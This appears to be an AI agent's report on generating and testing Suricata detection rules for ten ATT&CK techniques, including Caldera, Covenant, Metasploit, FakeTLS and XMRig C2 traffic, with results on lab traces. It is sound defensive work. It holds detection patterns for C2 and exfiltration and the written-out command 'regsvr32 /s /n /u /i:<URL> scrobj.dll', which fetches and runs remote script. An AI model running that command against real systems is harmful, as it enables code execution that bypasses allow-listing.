# suricata-G3 - issue #91 batch 3 (ATT&CK US26) rule-generation bundle

- **Engine:** Suricata 7.0.17 (image jasonish/suricata:7.0.17@sha256:6f915ca62512c985…, id 0b51818c4e0a), run through skills/suricata-rule-generator/scripts (pinned image, Docker only).
- **Skill:** suricata-rule-generator v1.9.0, run **unattended**. Every confirm or approve gate took the recommended answer, and the design choices are recorded below. No PR, no commit, no push, no git command.
- **Where:** all Suricata runs and tests ran on the DGX (dgx-spark-remote, Ubuntu arm64) under ~/experiments/attack-us26-b3/rulegen/suricata-G3/ (rules/, run.sh, evidence/test-<sid>/, evidence/cross/). Nothing ran on the Mac except fetching sources and check_attack_signal.py.
- **Date:** 2026-12-06. **Sids:** 1092520–1092528 used (1092522 and 1092529 deliberately left unused, see the no-rule list). Helper sid 1092540 (noalert flowbit).

## Overall status

**8 rules written for 10 captures; all 8 PASS** (1092524 is rev 2 and passes on the v3 FakeTLS trace) (fire on their lab attack trace; 0 alerts on the same-protocol lab benign traces and on all 8 benign-noise traces; no alert on any trace of another capture in an 85-trace cross replay; the only off-capture hits are the intended 5 on the extra Sandcat beacon trace caldera-beacon.pcap). Two captures have no rule: T1665 and T1585.001.

Rule classes, by strength of evidence:
- **Tool-faithful signatures (strong):** 1092520 Caldera Sandcat beacon, 1092521 Covenant default profile, 1092525 XMRig Stratum login. Each keys on a constant that sits verbatim in the tool's source at a pinned commit, fetched in this run.
- **Source-derived, tested on a reimplementation plus crafted traces:** 1092524 rev 2, FakeTLS client.c seed reuse (the key_share repeats bytes of the client random and session id). Rev 1 keyed on an all-zero ServerHello random that came from a lab reimplementation bug and was graded strong on that basis; that grade is withdrawn.
- **Format signature, cleartext variant only:** 1092526 regsvr32 COM scriptlet (the dataset row says TLS; see scope).
- **Heuristic:** 1092523 TLS without SNI to a server with an OpenSSL-default certificate.
- **Presence-only (named as such in msg and header):** 1092527 onedrive.live.com SNI, 1092528 www.googleapis.com SNI.

## Fairness statement
- **Given:** only the 10 G3 technique ids and capture metadata lines in the task, the batch-3 env and recipe, and the G3 lab traces and README.
- **Looked at:** ATT&CK technique pages (fetch_intel.py, this run: T1041, T1104, T1665, T1573.002, T1001.003, T1496, T1218.010, T1537, T1567.002, T1585.001); the public tool sources at pinned commits (Caldera Sandcat api.go, Metasploit uri_checksum.rb / reverse_http.rb / reverse_https.rb, Covenant DefaultHttpProfile.yaml, FakeTLS server.go / client.c, XMRig Client.cpp); LOLBAS Regsvr32; Atomic Red Team T1218.010 (md and RegSvr32.sct); OpenSSL apps/openssl.cnf; RFC 6066; RFC 8446; Suricata 7 TLS keyword docs. For traffic, only the batch-3 lab traces (all groups), the batch-2 refresh traces, and the shared benign-noise set.
- **Not touched:** nothing under ~/datasets/ on the DGX; no US26 or CSE-CIC-IDS2018 pcap, CSV or label; none of the paper's per-technique results; no other writer's work dir or rule file of this batch. No rule was run against dataset traffic.

## Lab method and provenance
- **Extra traces (crafted, for 1092524 rev 2):** lab/suricata/G3/faketls-clienthello-crafted.pcap (two ClientHellos built byte for byte from client.c craft_cli_hel, with a Python PRNG standing in for glibc rand(); the seed-reuse relation is kept) and faketls-clienthello-control-crafted.pcap (same layout, independent random). Both were written by a stdlib Python pcap writer, origin crafted. SHA256SUMS:
```
5e7067258f4a03e3951f0e4d96e486afca77f426f45046e5630412bc3541b614  faketls-clienthello-control-crafted.pcap
9f6b2d1bcf80d3db52f0488cb6a5693870b41b19be666a4858a239c8b7140b1e  faketls-clienthello-crafted.pcap
```
- **reimplementation:** all 10 G3 attack traces (lab/shared/G3/README.md). Each emits the documented default wire bytes of the real tool from its cited source at a pinned commit; payloads are inert.
- **real:** the 4 G3 benign traces (stdlib HTTP browsing, real TLS 1.2, generic JSON-RPC) and the 8 benign-noise scenarios.
- **crafted:** none.
- **Extra positive:** batch-3 caldera-http/caldera-beacon.pcap, another lab's Sandcat beacon with a Chrome UA on port 8888. It was passed as --extra and is not cyberlab evidence for this rule.
- **Trace paths:** test_rule.sh needs a verify.json next to each pcap. The traces/ copies carry <mode>.verify.json instead, so the tests used the byte-identical cyberlab out/ copies: ~/experiments/attack-us26-b3/labs/G3/<lab>/out/ (sha256 equal to G3-MANIFEST.tsv), and $SRG/examples/2026-12-05-attack-us26-batch2/lab/shared/benign-noise/out/ (sha256 equal to ~/experiments/attack-us26-b2/refresh/traces/benign-noise/). No sidecar was edited.
- **Variables:** all rules use any/any, so HOME_NET/EXTERNAL_NET were not needed (no --var).

## Per-technique result

Benign alerts cover the same-protocol lab benign traces plus all 8 benign-noise traces (browser-cdn-burst, dns, internet-scan, rdp, smb, tls-retry-reset, tls-retry-reset-nat, win-keepalive), every one passed as --benign. Every G3 rule was also replayed together on 85 traces: all batch-3 groups, the batch-2 refresh samba-ad, forced-auth and loic traces, and benign-noise. Each rule fired only on its own capture's trace, plus 1092520 on the extra Sandcat trace.

**What the benign-noise set actually exercises** (suricata.sh probe): no benign-noise trace contains TLS. Only browser-cdn-burst (71 HTTP tx) and win-keepalive (6 HTTP tx) contain HTTP. Their zero is therefore a real negative for the HTTP rules (1092520, 1092521, 1092526) and the raw-TCP rules (1092524, 1092525), and vacuous for the TLS rules (1092523, 1092527, 1092528). The TLS rules' negatives are the lab TLS traces only: g3-tls-c2 benign, g3-faketls benign and attack, and the sibling TLS modes.

| Capture | Rule (sid) | Class | Provenance | Attack alerts | Benign alerts | Gate |
|---|---|---|---|---|---|---|
| T1041-Exfiltration_Over_C2_Channel-HTTP | 1092520 | signature | g3-http-c2/caldera.pcap (reimpl., e6e0f8197c35) | 3 (+5 on extra caldera-beacon.pcap) | 0 (g3-http-c2 benign + 8 benign-noise; 0 on http-browse, sibling modes) | PASS |
| T1104-Multi-Stage_Channels | 1092521 | signature | g3-http-c2/covenant.pcap (reimpl., 737a54b624ca) | 3 | 0 (g3-http-c2 benign + 8 benign-noise) | PASS |
| T1665-Hide_Infrastructure-HTTP | none | - | g3-http-c2/msf-http.pcap | - | - | no rule (see below) |
| T1573.002-Encrypted_Channel-SSL | 1092523 (+ helper 1092540) | heuristic | g3-tls-c2/msf-tls.pcap (reimpl. over real TLS, 371ab88bf3c2) | 3 | 0 (g3-tls-c2 benign, g3-faketls benign; 8 benign-noise also 0 but they hold no TLS) | PASS |
| T1001.003-Data_Obfuscation-TLS | 1092524 rev 2 | signature (client.c seed reuse) | lab g3-faketls/attack.pcap v3 (reimplementation with a client.c-faithful ClientHello, b88e47d059ed7b6b…): 2. Earlier: v2 082c3853bb55fe6e… gave 0 (its client was not client.c-faithful); rev 1 gave 2 on v1 aa1458ef9222dad5…. Crafted client.c trace: 4 | 0 (g3-faketls benign, g3-tls-c2 benign, openssl-tls13-benign.pcap, crafted control, 8 benign-noise) | PASS |
| T1496-Resource_Hijacking | 1092525 | signature | g3-xmrig-stratum/attack.pcap (reimpl., 73c413a38c1c) | 1 | 0 (g3-xmrig-stratum benign JSON-RPC + 8 benign-noise) | PASS |
| T1218.010-System_Binary_Proxy_Execution-TLS | 1092526 | format signature, cleartext only | g3-http-c2/regsvr32.pcap (reimpl., 54031d9054af) | 2 | 0 (g3-http-c2 benign + 8 benign-noise) | PASS (lab); not expected on a TLS capture |
| T1537-Transfer_Data_to_Cloud_Account-TCP | 1092527 | presence-only | g3-tls-c2/cloud-onedrive.pcap (reimpl. over real TLS, 03c3f838a2c4) | 3 | 0 (g3-tls-c2 benign, g3-faketls benign + 8 benign-noise) | PASS |
| T1567.002-Exfiltration_over_Web_Service-TCP | 1092528 | presence-only | g3-tls-c2/cloud-gdrive.pcap (reimpl. over real TLS, c947126c0206) | 3 | 0 (same set) | PASS |
| T1585.001-Establish_Accounts-TCP | none | - | g3-http-c2/social.pcap | - | - | no rule (see below) |

**FPR on lab benign:** 0 alerts from 8/8 rules across 12 benign traces (4 G3 benign, 8 benign-noise), plus 0 on every non-matching trace in the 85-trace cross replay.

## How tested (run on the DGX)
```
. ~/experiments/attack-us26-b3/bin/env.sh
cd $B3/rulegen/suricata-G3
# run.sh <sid> <attack> <same-protocol benign...>; EXTRA="..." adds --extra; all 8 benign-noise traces are always --benign
EXTRA="$B3/traces/caldera-http/caldera-beacon.pcap ..." ./run.sh 1092520 $B3/labs/G3/g3-http-c2/out/caldera.pcap $B3/labs/G3/g3-http-c2/out/benign.pcap
#   -> $SRG/skills/suricata-rule-generator/scripts/test_rule.sh --rule rules/<sid>.<capture>.rules --sid <sid> --attack A --benign B... --benign <benign-noise>/*.pcap --extra X... --evidence evidence/test-<sid>
# cross replay: suricata.sh replay --rules rules --pcap P --out evidence/cross/<h>, for every pcap under $B3/traces and ~/experiments/attack-us26-b2/refresh/traces
```
Every test_rule.sh run ended in `RESULT PASS` (checksum mode none, the default). Evidence: evidence/test-<sid>/summary.txt on the DGX.

## How the attack works and how the rule detects it

### Rules 1092520 — T1041 Exfiltration over C2 channel (Caldera Sandcat, HTTP)

**Attack.** A Caldera Sandcat implant on the victim beacons to its Caldera server over HTTP. Each beacon is a POST to the server's /beacon endpoint whose body is a base64-encoded profile carrying the agent identity and the results of executed abilities, so collected data leaves inside the C2 channel itself. Sandcat also pulls payloads with POST /file/download.

**Signal.** HTTP, client to server: a POST whose normalized URI is exactly `/beacon` and whose whole body is one base64 string of 16 or more characters. It is distinctive because Sandcat hard-codes `API_BEACON = "/beacon"` and base64-encodes every beacon body. Ordinary POST bodies are forms, JSON or text, including the analytics "beacon" endpoints that share the path.

**Rule logic.** `alert http`, `flow:established,to_server`; `http.method` POST (bsize 4); `http.uri` content `/beacon` with startswith and endswith; `http.request_body` pcre `^[A-Za-z0-9+/]{16,}={0,2}$`. No threshold: every beacon alerts (3 on the lab trace; 5 on the other lab's beacon trace, which uses a different UA and port).

**Look-alikes.** Web analytics or telemetry endpoints named /beacon, if they POST a bare base64 blob. Most send JSON or form data, which the anchored base64 pcre rejects. The benign HTTP browsing traces stayed silent.

**Evasions.** Caldera lets operators change contact paths and use other contacts (HTTPS, DNS, TCP, websocket). HTTPS hides the URI and body completely. Chunked or very large bodies beyond the request-body inspection limit could also escape the pcre. The rule covers only the default HTTP contact.

**Sources.**
- Attack: https://raw.githubusercontent.com/mitre/sandcat/1a688193ede137bb62d99084823fefd06d7f3e7d/gocat/contact/api.go — Sandcat HTTP contact: API_BEACON "/beacon", base64-encoded beacon body, /file/download headers
- Attack: https://attack.mitre.org/techniques/T1041/ — Exfiltration Over C2 Channel
- Detection: none found — searched: ATT&CK T1041 page, Sandcat source

**References.**
- ATT&CK: T1041 https://attack.mitre.org/techniques/T1041/ — Exfiltration Over C2 Channel
- CAPEC: none found — searched: CAPEC STIX bundle via fetch_intel.py T1041 --capec (no pattern maps to it)
- CVE: none found — searched: ATT&CK T1041 page, Sandcat source (a C2 behaviour, no vulnerability)

### Rules 1092521 — T1104 Multi-stage channels (Covenant Grunt default HTTP profile)

**Attack.** After a first stage (here a remote session), the operator runs a Covenant Grunt that talks to a Covenant listener over HTTP as a second C2 stage. With the DefaultHttpProfile, the Grunt polls /en-us/index.html, /en-us/docs.html and /en-us/test.html. It sends a fixed Cookie and posts tasking output as `i=a19ea23062db990386a3a478cb89d52e&data=...&session=...`.

**Signal.** HTTP, client to server: a Cookie header holding `SESSIONID=1552332971750` together with `ASPSESSIONID=`. It is distinctive because 1552332971750 is a literal in Covenant's default profile, sent unchanged by every Grunt. A real server-issued session id differs per session.

**Rule logic.** `alert http`, `flow:established,to_server`; `http.cookie` content `SESSIONID=1552332971750` (fast_pattern) and content `ASPSESSIONID=`. It alerts on every Grunt request (3 on the lab trace: two GETs and the POST).

**Look-alikes.** Classic ASP sites set ASPSESSIONID cookies, but the 1552332971750 value would have to repeat by chance. None of the HTTP benign traces carried it.

**Evasions.** Any custom or edited HTTP profile, or an HTTPS listener, removes the constant. The RDP element of the dataset capture is not covered, and neither is the response side of the profile (Server: Microsoft-IIS/7.5, Hello World page), which the lab does not reproduce.

**Sources.**
- Attack: https://raw.githubusercontent.com/cobbr/Covenant/15b1fad37f29affb75c4652566d0123c20d5afd9/Covenant/Data/Profiles/DefaultHttpProfile.yaml — default profile: URLs, Cookie ASPSESSIONID={GUID}; SESSIONID=1552332971750, POST format
- Attack: https://attack.mitre.org/techniques/T1104/ — Multi-Stage Channels
- Detection: none found — searched: ATT&CK T1104 page, Covenant profile source

**References.**
- ATT&CK: T1104 https://attack.mitre.org/techniques/T1104/ — Multi-Stage Channels
- CAPEC: none found — searched: CAPEC STIX bundle via fetch_intel.py T1104 --capec (no pattern maps to it)
- CVE: none found — searched: ATT&CK T1104 page

### Rules 1092523 — T1573.002 Encrypted channel over SSL (Metasploit reverse_https with an OpenSSL certificate) — HEURISTIC

**Attack.** A Metasploit reverse_https payload connects back to the handler at the attacker's IP address and wraps all C2 in TLS. The handler presents a certificate the operator generated with OpenSSL. Application data is encrypted, so only the handshake is visible.

**ASSUMED:** the OpenSSL-default subject comes from the lab builder's shared certificate. Its link to the real capture is an inference from the capture's tool column ("Metasploit, OpenSSL"), not something observed.

**Signal.** TLS: the ClientHello carries no server_name extension, and the server Certificate (cleartext in TLS 1.2) has a subject with OpenSSL's default `O=Internet Widgits Pty Ltd`. It is distinctive because RFC 6066 forbids IP literals in SNI, so a client dialling an IP sends no SNI. A certificate made by `openssl req` with defaults keeps the placeholder organization, whereas public servers are reached by name and use CA-issued certificates. Neither part alone is used.

**Rule logic.** Helper 1092540 (`alert tls`, to_server, `tls.sni; bsize:>0`, flowbits:set g3.tls_sni, noalert) marks flows whose ClientHello had SNI. Rule 1092523 (`alert tls`, to_client) needs `flowbits:isnotset,g3.tls_sni` and `tls.cert_subject` content `Internet Widgits Pty Ltd`. It fires once per session (3 on the lab trace).

**Look-alikes.** Lab, IoT and internal appliances reached by IP with a default-OpenSSL self-signed certificate would alert. That is the main false-positive risk of this heuristic. The lab benign TLS (g3-tls-c2 benign) uses the same certificate but sends SNI and stays silent. None of the 8 benign-noise traces holds a TLS handshake (suricata.sh probe: tls 0 on all 8, rdp included), so their zero is vacuous for this rule. Its only real TLS negatives are g3-tls-c2 benign, g3-faketls benign, the two cloud-SNI traces and the FakeTLS attack trace.

**Evasions.** A handler certificate with a filled-in subject, a real or impersonated certificate loaded with the HandlerSSLCert option (reverse_http.rb passes datastore['HandlerSSLCert'] to the listener), connecting by hostname so SNI is sent, or TLS 1.3 (the certificate is encrypted). Most real operators would evade it. The rule is kept as a named heuristic, not a signature.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1573/002/ — Encrypted Channel: Asymmetric Cryptography
- Attack: https://raw.githubusercontent.com/rapid7/metasploit-framework/master/lib/msf/core/handler/reverse_https.rb — Metasploit reverse_https handler
- Attack: https://raw.githubusercontent.com/openssl/openssl/master/apps/openssl.cnf — organizationName_default = Internet Widgits Pty Ltd
- Detection: https://www.rfc-editor.org/rfc/rfc6066.txt — "Literal IPv4 and IPv6 addresses are not permitted in HostName", so IP-dialled clients send no SNI
- Detection: https://docs.suricata.io/en/suricata-7.0.0/rules/tls-keywords.html — tls.sni and tls.cert_subject sticky buffers

**References.**
- ATT&CK: T1573.002 https://attack.mitre.org/techniques/T1573/002/ — Encrypted Channel: Asymmetric Cryptography
- CAPEC: none found — searched: CAPEC STIX bundle via fetch_intel.py T1573.002 --capec (no pattern maps to it)
- CVE: none found — searched: ATT&CK T1573.002 page

### Rules 1092524 — T1001.003 Protocol impersonation (FakeTLS) — rev 2

**Attack.** FakeTLS disguises a C2 shell as TLS 1.3. The client sends a ClientHello modelled on OpenSSL's (TLS 1.3-only cipher list, an x25519 key_share and one of 14 well-known SNI names). The server answers with a canned ServerHello, ChangeCipherSpec and four fixed-length fake records (0x17, 0x343, 0x119 and 0x45 bytes) filled with math/rand bytes. Both sides then exchange "application_data" records that carry RC4-encrypted commands. There is no real key exchange.

**Signal.** TCP, client to server: the FakeTLS ClientHello. It has the cipher list `00 08 13 02 13 03 13 01 00 ff` with null compression, and an x25519 key_share whose first four bytes equal client_random[0], session_id[0], client_random[1] and session_id[1]. It is distinctive because client.c calls `srand(time(0))` before filling the 32 key_share bytes and again before filling the client random and session id interleaved (`cv_el_r1[i]=rand(); cv_el_r2[i]=rand();`). Within the same second the fields therefore repeat each other byte for byte. A real client draws them from a CSPRNG independently, so a 4-byte repeat happens by chance about once in 2^32.

**Rule logic.** `alert tcp`, `flow:established,to_server`. It anchors a ClientHello (`16 03 01` depth 3, type `01` at offset 5, `03 03` at offset 9, session id length `20` at offset 43, cipher list at offset 76). `byte_extract` takes random[0], random[1], sid[0] and sid[1]. The rule then finds the key_share header `00 33 00 26 00 24 00 1d 00 20` (variable offset, because the SNI length varies) and checks the next four bytes with relative `byte_test` against the extracted values. It gave 2 alerts on the v3 lab trace and 4 alerts for 2 handshakes on the crafted trace (a packet match and a stream match per handshake).

**Look-alikes.** OpenSSL TLS 1.3-only clients send the same cipher list and extensions, but their key_share is independent of the random and session id. The real OpenSSL TLS 1.3 benign trace, the crafted control (same layout, independent random) and the lab TLS 1.2 benign traces all gave 0.

**Evasions.** A FakeTLS build that seeds once, or uses a CSPRNG, removes the repeat. If the clock ticks between the two `srand(time(0))` calls (rare), the fields differ and the rule misses. The server side cannot be used: the ServerHello layout (`16 03 03 00 7a`, cipher `13 02`, supported_versions + x25519) is byte-identical to a real OpenSSL TLS 1.3 ServerHello (a ServerHello-layout test rule fired 5 times on openssl-tls13-benign.pcap). The fixed 0x17/0x343/0x119/0x45 records come after the handshake, where Suricata 7's default TLS encryption-handling stops raw content inspection (a test rule on `17 03 03 00 17` never fired, even on the attack trace).

**Revision history.** rev 1 keyed on an all-zero ServerHello random and session id. That matched the first lab trace (aa1458ef9222dad5…, 2 alerts), but it was a lab bug: server.go fills those fields with `rand.Read`. rev 2 is the seed-reuse rule above.

**Sources.**
- Attack: https://raw.githubusercontent.com/raykaryshyn/FakeTLS/a8895ce19251b648d2e215c9b960f34e03f7be2a/client.c — craft_cli_hel(): two `srand(time(0))` reseeds, key_share from `rand()`, interleaved client random and session id, cipher list `00 08 13 02 13 03 13 01 00 ff 01 00`
- Attack: https://raw.githubusercontent.com/raykaryshyn/FakeTLS/a8895ce19251b648d2e215c9b960f34e03f7be2a/server.go — serverHello(): fixed header and extension bytes, `rand.Read` random/session id/key_share, records 0x17/0x343/0x119/0x45
- Attack: https://attack.mitre.org/techniques/T1001/003/ — Data Obfuscation: Protocol or Service Impersonation
- Detection: https://www.rfc-editor.org/rfc/rfc8446.txt — ClientHello random, legacy_session_id and key_share semantics

**References.**
- ATT&CK: T1001.003 https://attack.mitre.org/techniques/T1001/003/ — Data Obfuscation: Protocol or Service Impersonation
- CAPEC: none found — searched: CAPEC STIX bundle via fetch_intel.py T1001.003 --capec (no pattern maps to it)
- CVE: none found — searched: ATT&CK T1001.003 page

### Rules 1092525 — T1496 Resource hijacking (XMRig Stratum)

**Attack.** The adversary downloads and runs the XMRig miner on the victim. XMRig connects to a mining pool over Stratum (line-delimited JSON-RPC over TCP, often port 3333), logs in with the wallet as user and its own agent string, receives jobs and submits shares, consuming the host's CPU.

**Signal.** TCP, client to server: a JSON-RPC message with `"method":"login"` (any whitespace) whose params contain `"agent"` and the string `XMRig/`. It is distinctive because XMRig's Client::login() always sends agent = its user agent `XMRig/<version> (...)`. Generic JSON-RPC services have no login method carrying a miner agent.

**Rule logic.** `alert tcp`, `flow:established,to_server`; content `"agent"`; content `XMRig/` (fast_pattern); pcre `"method"\s*:\s*"login"`. The contents are order-independent and whitespace-tolerant, because real XMRig emits compact rapidjson while the lab reimplementation emits spaced JSON. Any port. One alert per login.

**Look-alikes.** Other JSON-RPC traffic (the lab benign ping/status/get_info/version on the same port) stays silent. Legitimate, sanctioned XMRig mining would alert: the rule detects the miner, not intent (classtype policy-violation).

**Evasions.** A modified agent string (user-agent option or rebuilt binary), Stratum over TLS (common with pools on 443), proxies such as xmrig-proxy, or other miners. Shares (`submit` with job_id/nonce/result) are not used as a second signal.

**Sources.**
- Attack: https://raw.githubusercontent.com/xmrig/xmrig/05dd6dcc406799ba21914c2384f51cb2d59b45ce/src/base/net/stratum/Client.cpp — login request params login/pass/agent/rigid, submit params job_id/nonce/result, compact rapidjson Writer
- Attack: https://attack.mitre.org/techniques/T1496/ — Resource Hijacking
- Detection: none found — searched: ATT&CK T1496 page, XMRig source

**References.**
- ATT&CK: T1496 https://attack.mitre.org/techniques/T1496/ — Resource Hijacking
- CAPEC: none found — searched: CAPEC STIX bundle via fetch_intel.py T1496 --capec (no pattern maps to it)
- CVE: none found — searched: ATT&CK T1496 page

### Rules 1092526 — T1218.010 Regsvr32 remote COM scriptlet (cleartext variant)

**Attack.** The adversary runs `regsvr32 /s /n /u /i:<URL> scrobj.dll`. The signed binary fetches a remote Windows Script Component (.sct) over HTTP(S) and scrobj.dll executes the script inside it, which bypasses application allow-listing.

**Signal.** HTTP, server to client: a response body holding `<scriptlet` and, after it, `<registration`, the COM scriptlet layout scrobj.dll loads. It is distinctive because ordinary web responses do not serve Windows Script Component registration XML. Keying on the content rather than the URI or user agent covers any file name or extension (the extension does not matter to regsvr32).

**Rule logic.** `alert http`, `flow:established,to_client`; `file.data` content `<scriptlet` (nocase, fast_pattern) then content `<registration` (nocase, distance 0). One alert per scriptlet delivered (2 on the lab trace).

**Look-alikes.** Security research or documentation sites serving example .sct files as text, and developer use of Windows Script Components (rare today). None of the HTTP benign traces matched.

**Evasions.** HTTPS: the dataset capture is labelled TLS, where only the SNI is visible, so **this rule is not expected to fire on a TLS capture**. It covers the cleartext variant the lab reproduces. Compression is undone by Suricata's file.data, but heavy obfuscation of the XML (entity tricks, an unusual layout) may still evade it.

**Sources.**
- Attack: https://lolbas-project.github.io/lolbas/Binaries/Regsvr32/ — `regsvr32 /s /n /u /i:{REMOTEURL:.sct} scrobj.dll`
- Attack: https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1218.010/src/RegSvr32.sct — scriptlet layout `<scriptlet>` / `<registration ...>` / `<script>`
- Detection: none found — searched: LOLBAS Regsvr32 page (lists Sigma process rules only), Atomic Red Team T1218.010

**References.**
- ATT&CK: T1218.010 https://attack.mitre.org/techniques/T1218/010/ — System Binary Proxy Execution: Regsvr32
- CAPEC: none found — searched: CAPEC STIX bundle via fetch_intel.py T1218.010 --capec (no pattern maps to it)
- CVE: none found — searched: ATT&CK T1218.010 page, LOLBAS page

### Rules 1092527 — T1537 Transfer data to cloud account (OneDrive) — PRESENCE-ONLY

**Attack.** The adversary shares or syncs collected files to another account through OneDrive. On the network this is ordinary HTTPS to the OneDrive service, with the file content encrypted.

**Signal.** TLS ClientHello, client to server, with SNI exactly `onedrive.live.com`. This is presence-only: it shows that OneDrive is in use, not misuse. Benign OneDrive traffic carries the same SNI, so it is not distinctive of the attack.

**Rule logic.** `alert tls`, `flow:established,to_server`; `tls.sni` content `onedrive.live.com` nocase, bsize 17 (exact match). One alert per TLS session (3 on the lab trace).

**Look-alikes.** All legitimate consumer OneDrive use alerts. Business OneDrive (*.sharepoint.com) and OneDrive's other hostnames do not.

**Evasions.** Other OneDrive or Graph API hostnames, ECH (encrypted SNI), or any other cloud provider.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1537/ — Transfer Data to Cloud Account
- Detection: https://docs.suricata.io/en/suricata-7.0.0/rules/tls-keywords.html — tls.sni sticky buffer with exact-match idiom

**References.**
- ATT&CK: T1537 https://attack.mitre.org/techniques/T1537/ — Transfer Data to Cloud Account
- CAPEC: none found — searched: CAPEC STIX bundle via fetch_intel.py T1537 --capec (no pattern maps to it)
- CVE: none found — searched: ATT&CK T1537 page

### Rules 1092528 — T1567.002 Exfiltration to cloud storage (Google Drive) — PRESENCE-ONLY

**Attack.** The adversary uploads collected data from the host to Google Drive through the Google API endpoint over HTTPS instead of the C2 channel, for example with a script or rclone. Content and paths are encrypted.

**Signal.** TLS ClientHello, client to server, with SNI exactly `www.googleapis.com`. This is presence-only and the weakest rule here: the host also serves many other Google APIs, so benign Google API clients carry the same SNI. It is not distinctive of exfiltration.

**Rule logic.** `alert tls`, `flow:established,to_server`; `tls.sni` content `www.googleapis.com` nocase, bsize 18. One alert per TLS session (3 on the lab trace).

**Look-alikes.** Any benign software using Google APIs on www.googleapis.com. A high false-positive rate is expected on real enterprise traffic. The browser-cdn-burst benign-noise trace stayed silent.

**Evasions.** Other Google hostnames (content.googleapis.com, drive.google.com), ECH, or other cloud storage.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1567/002/ — Exfiltration Over Web Service: Exfiltration to Cloud Storage
- Detection: https://docs.suricata.io/en/suricata-7.0.0/rules/tls-keywords.html — tls.sni sticky buffer

**References.**
- ATT&CK: T1567.002 https://attack.mitre.org/techniques/T1567/002/ — Exfiltration Over Web Service: Exfiltration to Cloud Storage
- CAPEC: none found — searched: CAPEC STIX bundle via fetch_intel.py T1567.002 --capec (no pattern maps to it)
- CVE: none found — searched: ATT&CK T1567.002 page

## No-rule captures

- **T1665-Hide_Infrastructure-HTTP (Metasploit behind a proxy):** no rule. Three candidate signals were rejected:
  - **Stager URI checksum.** The tool-faithful signal is the URI whose checksum8 is 92 (URI_CHECKSUM_INITW), from uri_checksum.rb. Suricata 7 rules cannot compute a byte sum without Lua, and the harness mounts only the rule file, so no Lua script can be loaded.
  - **The literal lab URI.** `/aaa9` is lab-specific and only 4 characters, while the fetched source sets `URI_CHECKSUM_MIN_LEN = 5`. Its UUID mode builds longer URIs (`URI_CHECKSUM_UUID_MIN_LEN = URI_CHECKSUM_MIN_LEN + UUID UriLength`, up to `URI_CHECKSUM_CONN_MAX_LEN = 128`). A rule on it would fit the lab, not the tool.
  - **Proxy headers.** `Via` and `X-Forwarded-For` are routine on proxied web traffic, and the MSF user agent is randomized (`Rex::UserAgent.random` in reverse_http.rb).
  - Hiding infrastructure behind a proxy is meant to look like ordinary proxied web traffic. A Lua checksum rule (sid 1092522 reserved) is the way forward if the harness gains Lua script mounting.
- **T1585.001-Establish_Accounts-TCP (social media account creation):** no rule.
  - Account registration is not malicious on the wire. Over real HTTPS it shows only the SNI of github.com, facebook.com or signup.live.com, the same as any legitimate sign-up.
  - The cleartext POST /signup with a Host header in the lab trace does not exist on the real sites, so a rule on it would be lab-fitting. A presence-only signup SNI rule was considered and dropped: it would flag ordinary users, it is a pre-compromise activity done from attacker infrastructure, and it rarely crosses the defended network. Sid 1092529 is reserved.

## Deviations
- Traces were taken from the byte-identical cyberlab out/ copies rather than ~/experiments/attack-us26-b3/traces/, because test_rule.sh needs a verify.json next to the pcap (see Lab method). Hashes match the manifest.
- Capture profiles (`--profiles rule-test`) were not run: the benign-noise out dir has no rule-test profiles, and the gate here is checksum mode none.
- No tests/ registration or regression.sh: the batch keeps rules in examples/…/rules-suricata/, and the orchestrator owns integration and commits.
- **1092520 was widened after the first lab test.** The first version (body starts with `eyJ`, the base64 of `{"`) fired on 2 of the 3 lab beacons. The third beacon carries base64 of raw rows, not base64 JSON. The rule was then widened to "the whole body is one base64 string", which fired on 3 of 3. This change was driven by the lab trace. It stays faithful to the source, which base64-encodes every beacon body (api.go), but the order of events is recorded here. The XMRig lab JSON is spaced, while real XMRig is compact, so the rule is whitespace-tolerant.
- **1092524 revised to rev 2 (2026-12-06, at the orchestrator's request).** The g3-faketls attack trace was regenerated (old aa1458ef9222dad5…, new 082c3853bb55fe6ef2f265336166ca9bdb4fd512884101dc8178adf1f724b0e2) after the all-zero ServerHello was found to be a lab bug. rev 2 test (test_rule.sh, same benign set plus openssl-tls13-benign.pcap sha256 6bc60444b3140e06… as --extra): FAIL attack on the new lab trace (0 alerts), all benign 0, crafted client.c trace 4 alerts. Note for the lab builder: regenerate the g3-faketls client from client.c (seed reuse, OpenSSL extension block) so it can serve as cyberlab evidence.
- **1092524 rev 2 re-tested on lab trace v3 (2026-12-06).** g3-faketls attack.pcap was regenerated with a ClientHello byte-faithful to client.c, sha256 b88e47d059ed7b6b59c9a18b71fb7c5db849b5d24ef9b310ce9991f004c550ce. test_rule.sh with the same benign set gave RESULT PASS: 2 alerts on v3, 0 on every benign trace and on the openssl-tls13 and control extras. The rule was not changed. Trace history: v1 aa1458ef9222dad5… (all-zero ServerHello bug; rev 1), v2 082c3853bb55fe6e… (0 for rev 2), v3 b88e47d059ed7b6b… (2 for rev 2).
